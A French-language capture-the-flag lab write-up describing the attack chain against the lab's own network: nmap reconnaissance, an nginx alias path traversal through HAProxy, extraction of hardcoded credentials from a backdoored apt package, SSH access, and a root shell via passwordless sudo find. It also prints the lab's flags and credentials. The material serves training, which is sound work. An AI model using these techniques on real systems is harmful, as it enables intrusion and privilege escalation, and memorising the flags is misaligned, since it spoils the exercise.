# Partie 2 - Plan d'attaque

Cette partie decrit la recuperation des trois flags depuis le poste attaquant (VLAN users).
Les commandes se lancent depuis le conteneur `attacker` :

```
make shell-attacker
cd /opt/attack
```

Les scripts automatises correspondants sont dans `attack/`. Pour tout enchainer : `make attack`
(echoue si l'un des trois flags n'est pas obtenu).

![Chaine d'attaque](schemas/out/chaine-attaque.png)

## Etape 1 - Reconnaissance reseau

Script : `attack/01_recon.sh`

```
nmap -sn 10.10.100.0/24
nmap -sV -p- --open 10.10.100.30 10.10.100.20
nmap -p 443 --script ssl-cert 10.10.100.30
```

Resultat attendu : le load balancer HAProxy (80 et 443/tcp) et le bastion SSH (22/tcp). Le serveur web
n'est pas joignable directement depuis le VLAN users. Le certificat TLS du load balancer revele les
noms servis : `apt.ctf.local` et `grafana.ctf.local`. Le poste attaquant les resout grace aux
entrees ajoutees a son `/etc/hosts` et fait confiance a la CA du lab.

Ce balayage genere un pic de flux rejetes par VyOS, visible dans Grafana.

## Etape 2 - Exploration du service web

Script : `attack/02_enum_web.sh`

```
curl -s https://apt.ctf.local/
gobuster dir -u https://apt.ctf.local -w wordlist.txt      # ou repli curl
curl -s https://apt.ctf.local/debian/
curl -s https://apt.ctf.local/files/
curl -s -o /dev/null -w '%{http_code}' https://grafana.ctf.local/   # 403 depuis users
```

On decouvre :

- le depot apt `/debian/` (listable) et les instructions pour l'ajouter a un poste ;
- le partage `/files/` dont les notes mentionnent un dossier `secret` voisin ;
- que Grafana est refuse depuis le VLAN users.

## Etape 3 - Exploitation web

Script : `attack/03_exploit_web.sh`

### 3a. Path traversal (mauvaise config alias)

```
curl -s --path-as-is "https://apt.ctf.local/files../secret/creds.txt"
```

HAProxy transmet le chemin tel quel : la mauvaise configuration de nginx reste exploitable a travers
le load balancer. Le fichier contient le **flag 1** et le compte du bastion, mais plus son mot de
passe :

```
flag{gl4ce_alias_tr4versal_dmz}
user     : deploy
password : retire de ce fichier, il est desormais embarque dans le paquet
           apt-helper du depot apt.ctf.local (script de post-installation)
```

La variante encodee `/files%2e%2e/secret/creds.txt` fonctionne aussi (nginx decode l'URI).

### 3b. Recuperation et analyse du paquet backdoore

Le depot est un vrai depot apt signe : on l'ajoute au poste attaquant et on telecharge le paquet
avec apt, sans l'installer.

```
curl -fsS -o /etc/apt/keyrings/ctf.gpg https://apt.ctf.local/debian/ctf-archive-keyring.gpg
echo "deb [signed-by=/etc/apt/keyrings/ctf.gpg] https://apt.ctf.local/debian bookworm main" \
  > /etc/apt/sources.list.d/ctf.list
apt-get update
apt-get download apt-helper
dpkg-deb -e apt-helper_1.0_all.deb ./control
cat ./control/postinst
```

Le script `postinst` contient les identifiants en dur (compromission de chaine
d'approvisionnement) :

```
DEPLOY_USER="deploy"
DEPLOY_PASS="S3rv1ceD3ploy2026"
```

Le script `03_exploit_web.sh` les extrait et les transmet a l'etape 4 via `/tmp/ctf-attack.env`.

## Etape 4 - Acces au bastion et elevation de privileges

Script : `attack/04_bastion.sh`

### 4a. Connexion SSH (flag 2)

```
ssh deploy@10.10.100.20       # mot de passe : S3rv1ceD3ploy2026
cat ~/flag.txt
```

```
flag{feu_ssh_creds_fuit3es}
```

### 4b. Privesc via sudo find (flag 3)

Le compte `deploy` peut lancer `find` en root sans mot de passe :

```
sudo -l
sudo find /root -maxdepth 1 -name flag -exec cat {} \;
```

ou, pour obtenir un shell root complet :

```
sudo find . -maxdepth 0 -exec /bin/sh \;
cat /root/flag
```

```
flag{guerrier_r00t_sud0_sans_mdp}
```

## Recapitulatif des flags

| Flag | Valeur | Obtention |
|------|--------|-----------|
| 1 | `flag{gl4ce_alias_tr4versal_dmz}` | path traversal nginx |
| 2 | `flag{feu_ssh_creds_fuit3es}` | SSH avec les identifiants du paquet |
| 3 | `flag{guerrier_r00t_sud0_sans_mdp}` | privesc sudo find |
